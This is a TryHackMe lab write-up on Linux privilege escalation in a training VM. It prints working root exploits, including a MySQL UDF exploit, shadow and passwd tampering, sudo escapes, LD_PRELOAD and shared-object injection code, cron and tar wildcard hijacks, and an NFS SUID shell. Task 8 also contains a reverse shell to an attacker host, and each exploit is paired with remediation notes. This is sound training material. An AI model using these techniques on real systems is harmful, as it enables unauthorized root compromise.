
TryHackMe - Linux PrivEsc
Room: https://tryhackme.com/room/linuxprivesc
Target: Debian VM, user user -> root

Enumeration
id
hostname
uname -a
cat /etc/passwd
cat /etc/shadow
sudo -l
crontab -l
cat /etc/crontab
ls -la /etc/cron.d/
find / -perm -4000 2>/dev/null
getcap -r / 2>/dev/null
cat /etc/exports
ls -la /home/user/
history
Task 2 - Service Exploit - MySQL UDF
What was found
MySQL running as root. UDF exploit available on VM.

ls /home/user/tools/mysql-udf/
Proof
cd /home/user/tools/mysql-udf
gcc -g -c raptor_udf2.c -fPIC
gcc -g -shared -Wl,-soname,raptor_udf2.so -o raptor_udf2.so raptor_udf2.o -lc
mysql -u root -p
# in mysql:
use mysql;
create table foo(line blob);
insert into foo values(load_file('/home/user/tools/mysql-udf/raptor_udf2.so'));
select * from foo into dumpfile '/usr/lib/mysql/plugin/raptor_udf2.so';
create function do_system returns integer soname 'raptor_udf2.so';
select do_system('cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash');
/tmp/rootbash -p
whoami # root
Risk
Services running as root + known exploit = full root compromise.

Task 3 - Weak File Permissions - Readable /etc/shadow
What was found
/etc/shadow world-readable. Hashes exposed.

ls -l /etc/shadow
cat /etc/shadow
Proof
# example hash from shadow, only hash field:
# $6$<salt>$<hash>
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
john --show hash.txt
ssh root@<TARGET_IP>
Risk
Offline cracking of root password. Fix: /etc/shadow must be 640 root:shadow, not world-readable.

Task 4 - Weak File Permissions - Writable /etc/shadow
What was found
/etc/shadow world-writable.

Proof
Generate new hash and replace root hash:

mkpasswd -m sha-512 123456
# or
openssl passwd -6 123456
Edit /etc/shadow with vi, replace root hash with new hash.

ssh root@<TARGET_IP>
# password: 123456
whoami # root
Risk
Anyone can overwrite root password. Fix: remove world-writable permission.

Task 5 - Weak File Permissions - Writable /etc/passwd
What was found
/etc/passwd world-writable.

Proof
Create new root user:

openssl passwd -1 newpassword
# add line:
newroot:<hash>:0:0:root:/root:/bin/bash
Or remove root password x -> empty:

# root::0:0:root:/root:/bin/bash
su newroot
id # uid=0(root)
Risk
Full root via passwd manipulation. Fix: /etc/passwd must be 644, not writable.

Task 6 - Sudo - Shell Escape Sequence
What was found
sudo -l
# user can run: iftop, find, nano, vim, man, awk, less, ftp, nmap, more, apache2
Proof
sudo find /home -exec /bin/bash \;
sudo vim -c '!sh'
sudo awk 'BEGIN {system("/bin/sh")}'
sudo less /etc/hosts
!/bin/bash
sudo nmap --interactive
!sh
sudo man man
!/bin/bash
For apache2 - no GTFOBins shell escape, abuse -f to load config that runs as root:

sudo apache2 -f /home/user/tools/sudo/apache2.conf
# config contains: LoadModule ... / User/Group root, or script that spawns shell
Risk
Sudo with NOPASSWD on interactive binaries = root. Fix: least privilege, no NOPASSWD, use NOEXEC where possible.

Task 7 - Sudo - Environment Variables
What was found
sudo -l shows env_keep+=LD_PRELOAD or LD_LIBRARY_PATH allowed for iftop / apache2.

Proof - LD_PRELOAD
// /tmp/preload.c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
void _init() {
  unsetenv("LD_PRELOAD");
  setresuid(0,0,0);
  system("/bin/bash -p");
}
gcc -fPIC -shared -o /tmp/preload.so /tmp/preload.c -nostartfiles
sudo LD_PRELOAD=/tmp/preload.so iftop
whoami # root
Proof - LD_LIBRARY_PATH
ldd /usr/sbin/apache2 | grep libcrypt
# libcrypt.so.1
Create malicious libcrypt.so.1 in /tmp, then:

sudo LD_LIBRARY_PATH=/tmp apache2
whoami # root
Risk
Sudo preserving dangerous env vars allows code injection as root. Fix: Defaults env_reset, env_delete LD_PRELOAD, LD_LIBRARY_PATH.

Task 8 - Cron - File Permissions
What was found
Root cron job runs writable script overwrite.sh / backup.sh.

cat /etc/crontab
ls -l /home/user/overwrite.sh
Original:

#cd /home/admin/1/2/3/Results
#zip -r /home/admin/download.zip ./*
Proof
cat > /home/user/overwrite.sh <<'EOF'
#!/bin/bash
bash -i >& /dev/tcp/<KALI_IP>/3333 0>&1
EOF
On Kali:

nc -lvnp 3333
Wait for cron, get shell:

whoami # root
Risk
Writable cron script executed by root = root. Fix: scripts owned by root, 755, not writable by others.

Task 9 - Cron - PATH Environment Variable
What was found
/etc/crontab has writable PATH, and cron job calls binary without full path:

cat /etc/crontab
# PATH=/home/user:/usr/local/sbin:...
# * * * * * root overwrite.sh
echo $PATH
Proof
Create malicious binary with same name in writable PATH dir:

cat > /home/user/overwrite.sh <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash
EOF
chmod +x /home/user/overwrite.sh
Wait for cron, then:

/tmp/rootbash -p
whoami # root
Risk
PATH hijack. Fix: use absolute paths in cron, secure PATH, do not include user-writable dirs.

Task 10 - Cron - Wildcards
What was found
Root cron runs tar with wildcard * in user-writable dir:

cat /home/user/backup.sh
# tar czf /tmp/backup.tar.gz *
cat /etc/crontab
Proof
Tar checkpoint abuse:

cd /home/user
echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' > shell.sh
echo '' > '--checkpoint=1'
echo '' > '--checkpoint-action=exec=sh shell.sh'
Wait for cron, then:

/tmp/rootbash -p
whoami # root
rm -- '--checkpoint=1' '--checkpoint-action=exec=sh shell.sh' shell.sh
Risk
Wildcard in cron + tar = command injection as root. Fix: no wildcards, use -- and absolute paths, or avoid tar in cron.

Task 11 - SUID - Known Exploit - exim
What was found
find / -perm -4000 2>/dev/null
# /usr/bin/exim4 vulnerable to CVE-2016-1531
Proof
/home/user/tools/suid/exim/cve-2016-1531.sh
whoami # root
Risk
Outdated SUID binary with public exploit. Fix: patch, remove SUID if not needed.

Task 12 - SUID - Shared Object Injection
What was found
ls -l /usr/local/bin/suid-so
strace /usr/local/bin/suid-so 2>&1 | grep -i libcalc
# open("/home/user/.config/libcalc.so") - missing
Proof
// /home/user/.config/libcalc.c
#include <stdio.h>
#include <stdlib.h>
static void inject() __attribute__((constructor));
void inject() {
  setuid(0);
  system("/bin/bash -p");
}
mkdir -p /home/user/.config
gcc -shared -fPIC -o /home/user/.config/libcalc.so /home/user/.config/libcalc.c
/usr/local/bin/suid-so
whoami # root
Risk
SUID binary loading SO from user-writable path. Fix: use absolute path, RPATH, do not load from home.

Task 13 - SUID - Environment Variable
What was found
ls -l /usr/local/bin/suid-env
strings /usr/local/bin/suid-env
# calls service without absolute path
Proof
cat > /tmp/service <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash
EOF
chmod +x /tmp/service
PATH=/tmp:$PATH /usr/local/bin/suid-env
/tmp/rootbash -p
whoami # root
Risk
SUID binary using relative path + PATH. Fix: always use absolute paths.

Task 14 - SUID - Abusing Shell Features (#1)
What was found
/usr/local/bin/suid-env2 uses absolute path /usr/sbin/service, but old bash allows function export.

Proof
function /usr/sbin/service { cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash; }
export -f /usr/sbin/service
/usr/local/bin/suid-env2
/tmp/rootbash -p
whoami # root
Risk
Old bash function export bypass. Fix: update bash, use absolute paths + env clean.

Task 15 - SUID - Abusing Shell Features (#2)
What was found
Bash < 4.4 vulnerable to SHELLOPTS + PS4 env injection. Binary /usr/local/bin/suid-env2 with SUID.

Proof
env -i SHELLOPTS=xtrace PS4='$(cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash)' /usr/local/bin/suid-env2
/tmp/rootbash -p
whoami # root
Risk
Bash version vulnerability. Fix: patch bash to >= 4.4.

Task 16 - Passwords & Keys - History Files
What was found
Passwords in history files:

cat ~/.bash_history
cat /home/user/.bash_history
cat /root/.bash_history 2>/dev/null
grep -i pass ~/.*history /home/*/.bash_history 2>/dev/null
Proof
Found password in history, reuse via su / ssh:

su root
# password from history
whoami # root
Risk
Cleartext passwords in history. Fix: clear history, HISTCONTROL=ignorespace, never type passwords in CLI.

Task 17 - Passwords & Keys - Config Files
What was found
Cleartext password in config:

grep -r -i "password" /home/user/ 2>/dev/null
cat /home/user/myvpn.ovpn
cat /home/user/config.php
Proof
Use found password:

su root
# or
ssh user@<TARGET_IP>
Risk
Hardcoded credentials. Fix: use vault, env vars, hashed secrets, restrict permissions.

Task 18 - Passwords & Keys - SSH Keys
What was found
Private SSH key world-readable:

ls -la /home/user/
ls -la /home/user/.ssh/
cat /home/user/.ssh/id_rsa
# root_key found
ls -l /home/user/root_key
Proof
Copy key to Kali, fix perms, SSH as root:

scp user@<TARGET_IP>:/home/user/root_key /tmp/root_key
chmod 600 /tmp/root_key
ssh -i /tmp/root_key root@<TARGET_IP>
whoami # root
Risk
Private key readable = root SSH. Fix: private keys 600, never share, never world-readable.

Task 19 - NFS - no_root_squash
What was found
cat /etc/exports
# /tmp *(rw,sync,insecure,no_root_squash,no_subtree_check)
showmount -e <TARGET_IP>
Proof
On Kali:

mkdir /tmp/nfs
mount -o rw,vers=3 <TARGET_IP>:/tmp /tmp/nfs
cat > /tmp/nfs/shell.c <<'EOF'
int main(){ setuid(0); setgid(0); system("/bin/bash"); return 0; }
EOF
gcc /tmp/nfs/shell.c -o /tmp/nfs/shell
chmod +s /tmp/nfs/shell
On target:

/tmp/shell
whoami # root
Risk
no_root_squash lets remote root = local root. Fix: use root_squash, restrict hosts, noexec,nosuid.

Task 20 - Kernel Exploits
What was found
Old kernel, last resort:

uname -a
cat /etc/os-release
Proof
# on target
/home/user/tools/kernel-exploits/linux-exploit-suggester.sh
# suggests CVE, e.g. DirtyCow / OverlayFS
gcc -o exploit exploit.c -lpthread
./exploit
whoami # root
Risk
Unpatched kernel. Fix: patch kernel, update OS.

Task 21 - PrivEsc Scripts - Automation
What was found
Manual enumeration done. Confirm with automation, do not rely on it alone.

Proof
# LinPEAS
curl -L https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh -o /tmp/linpeas.sh
chmod +x /tmp/linpeas.sh
/tmp/linpeas.sh

# LinEnum
./LinEnum.sh

# linux-smart-enumeration
./lse.sh -l 1
Scripts confirm same findings: SUID, sudo, cron, writable files, capabilities.

Risk
Automation helps, but manual understanding is required. Always verify manually.

Summary
All techniques lead to same result: low user -> root.

Main causes:

Weak file permissions
Sudo / SUID misconfig
Cron misconfig
Cleartext passwords / keys
Old software / kernel
NFS misconfig
Fix: least privilege, patch, secure permissions, no cleartext secrets, audit cron/sudo/SUID/NFS.

